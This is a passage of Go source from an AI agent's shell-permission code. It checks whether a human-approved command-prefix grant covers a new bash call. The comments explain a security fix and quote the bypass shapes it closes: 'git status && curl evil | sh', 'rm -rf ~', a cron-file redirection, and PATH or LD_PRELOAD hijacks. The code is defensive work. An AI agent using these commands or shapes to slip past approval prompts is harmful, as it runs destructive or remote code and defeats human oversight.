// classic "ask" tool-policy path (resolveAskPolicy) can ALSO consult a D4
// prefix grant, not only the exact-fingerprint one, without pkg/agent
// reimplementing D3's resolve-and-verify itself.
//
// ok is false when args carries no usable "command" string, the command is
// not a SINGLE segment (review finding #1 — see below), the segment is not
// "simple" (finding #1/#2), or the command's head cannot be confidently
// resolved without normalisation (finding #2) — the caller MUST treat that
// as "no prefix grant can apply," never as a match.
//
// # Review findings #1 and #2 (2026-09-23 security fix lane)
//
// Before this fix, this function resolved the head of the WHOLE raw command
// string via shellCommandHeadDetailed and then tokenised the WHOLE command
// for argument words — with no chain-operator splitting at all. A prefix
// grant recorded for "git status" therefore matched "git status && curl
// evil | sh" (the trailing words after "status" were never inspected
// beyond a simple ArgPrefix "starts-with" comparison, which by definition
// never notices what comes AFTER the matched prefix), "git status \nrm -rf
// ~" (same shape via a newline), and "git status > /etc/cron.d/x" (a
// redirection riding along as more "argument words"). It also discarded
// shellCommandHeadDetailed's third return (normalised), so "./git status"
// (a directory-stripped head) and "PATH=/tmp/evil git status"/
// "LD_PRELOAD=/tmp/evil.so git status" (a silently-skipped env-assignment
// prefix — the REAL, correctly-resolved git still runs, just under an
// attacker-controlled environment) all matched too.
//
// The fix: require EXACTLY one D3 segment (splitShellSegments — the same
// splitter D3's own EvaluateCommand uses, so the two can't drift, per the
// finding's own instruction), require shellrule.IsSimpleSegment on that one
// segment (closes the redirection/substitution/subshell/env-assignment
// shapes in one gate, shared with FullyAllowed's identical fix), and
// require an UN-normalised head (closes the look-alike/case-fold/directory-
// strip shape) before ever resolving or tokenising anything.
func bashPrefixMatchInputs(args map[string]any) (resolvedBinary string, argWords []string, runInBackground bool, ok bool) {
	command, _ := args["command"].(string)
	if command == "" {
		return "", nil, false, false
	}
	runInBackground = getBoolArg(args, "run_in_background")

	segments := splitShellSegments(command)
	if len(segments) != 1 {
		// A prefix grant is a single-segment concept — BashPrefixGrantFor
		// never derives one for a chained command (its own len(segments)!=1
		// check). The CHECK side must refuse the identical shape: without
		// this, a grant for "git status" would settle "git status && curl
		// evil | sh" because the old code only ever inspected the FIRST
		// segment's head, never noticed a second command chained after it.
		return "", nil, runInBackground, false
	}
	seg := segments[0]

	if !shellRuleSimpleSegment(seg) {
		// Redirection, command/process substitution, a subshell/grouping,
		// or a leading env-assignment prefix — none of these may ever be
		// silently settled by a prefix grant, even when a resolvable head
		// still sits at the front of the segment.
		return "", nil, runInBackground, false
	}

	head, fromExpansion, normalised := shellCommandHeadDetailed(seg)
	if fromExpansion || normalised || head == "" {
		// A normalised head (case-folded, directory-prefix stripped —
		// "./git", "GIT") must never satisfy a grant recorded against the
		// real, resolved binary; that is exactly the look-alike shape
		// FR-040 exists to refuse.
		return "", nil, runInBackground, false
	}
	path := os.Getenv("PATH")
	resolved, err := shellrule.ResolveBinary(head, path)
	if err != nil {
		return "", nil, runInBackground, false
	}
	words, tokOK := tokenizeShellWords(seg)
	if !tokOK {
		return "", nil, runInBackground, false
	}
	_, args2 := resolveShellHead(words)
	return resolved, args2, runInBackground, true
}

// shellRuleSimpleSegment applies shellrule.IsSimpleSegment using this
// package's own shellRuleOptions() platform selection, so the D4
// prefix-grant check and the D3 FullyAllowed fast path share one
// definition of "simple" (review finding #1's own instruction: "use the
// same segment splitter everywhere so the sites can't drift").
func shellRuleSimpleSegment(seg string) bool {
	return shellrule.IsSimpleSegment(seg, shellRuleOptions().Platform)
}

// BashPrefixGrantCheck is the seam CheckGrantOrRequestApproval's own
// bash-specific extension (pkg/agent/loop_policy.go) calls — kept here, and
// exported, so pkg/agent never needs its own copy of D3's resolve-and-verify
// logic. Returns false whenever grants is nil (the store's own
// nil-receiver safety already guarantees this, but the explicit check keeps
// this function's contract self-evident without relying on a reader already
// knowing that fact about *security.ApprovalGrantStore).
func BashPrefixGrantCheck(grants *security.ApprovalGrantStore, sessionID, agentID, toolName string, args map[string]any) bool {
	if grants == nil {
		return false
	}
	resolvedBinary, argWords, runInBackground, ok := bashPrefixMatchInputs(args)
	if !ok {
		return false
	}
	return grants.IsPrefixAllowed(sessionID, agentID, toolName, resolvedBinary, argWords, runInBackground)
}

// isPrefixGrantWrapperHead reports whether word is a wrapper head (ADR-092
// D4 FR-026) a prefix grant must never be offered for: a prefix derived from
// one of them is the wrapper alone (or "sh -c"), which would approve every
// later command run through that wrapper — so the approval is recorded as
// exact instead. Reuses shellrule.IsWrapperCommand — the R3 fix's single
// canonical wrapper list — rather than a second, independently maintained
// map; "sh" (in any letter case, shellrule.IsShHead) is checked separately
// because it is an INTERPRETER in R3's taxonomy (its own real command is
// invisible to the rule engine, handled by R3's interpreter fail-closed
// path), not a "command wrapper". It is excluded for every argument shape:
// SuggestedPrefix special-cases "sh -c" into a two-word prefix, and a
// script-file call such as "sh build.sh" would otherwise be offered a prefix
// that ignores which folder the script is read from.
func isPrefixGrantWrapperHead(word string) bool {
	return shellrule.IsWrapperCommand(word) || shellrule.IsShHead(word)
}

// BashPrefixGrantFor derives the D4 "prefix" scope grant for a bash call a
// human approved with scope=prefix, from the approval's own recorded args
// (never from client input). It uses the same resolution
// BashPrefixGrantCheck matches against (resolved head binary, argument
// words, run_in_background) and FR-026's suggested prefix for the argument
// part, so a recorded grant is exactly what the check side will find.
//
// ok is false — the caller records an exact grant instead, the safe
// direction — when no narrower-than-the-program prefix exists:
//   - the command has more than one segment (`a && b`, `a | b`): the
//     argument words of a single prefix would span into the next
//     segment's command;
//   - Windows (FR-041: exact-command grants only), an unresolvable head,
//     or a blind spot;
//   - the prefix is the bare program (`ls`) or a wrapper (`sudo …`,
//     `sh -c …`), which would approve every later use of it.
func BashPrefixGrantFor(args map[string]any) (security.ShellPrefixGrant, bool) {
	command, _ := args["command"].(string)
	if command == "" || len(splitShellSegments(command)) != 1 {
		return security.ShellPrefixGrant{}, false
	}
	resolved, _, runInBackground, ok := bashPrefixMatchInputs(args)
	if !ok {
		return security.ShellPrefixGrant{}, false
	}
	opts := shellRuleOptions()
	prefix, ok := shellrule.SuggestedPrefix(command, opts.Platform, opts.HeadResolver)
	if !ok {
		return security.ShellPrefixGrant{}, false
	}
	words := strings.Fields(prefix)
	if len(words) < 2 || isPrefixGrantWrapperHead(words[0]) {
		return security.ShellPrefixGrant{}, false
	}
	return security.ShellPrefixGrant{
		Binary:          resolved,
		ArgPrefix:       strings.Join(words[1:], " "),
		RunInBackground: runInBackground,
	}, true
}
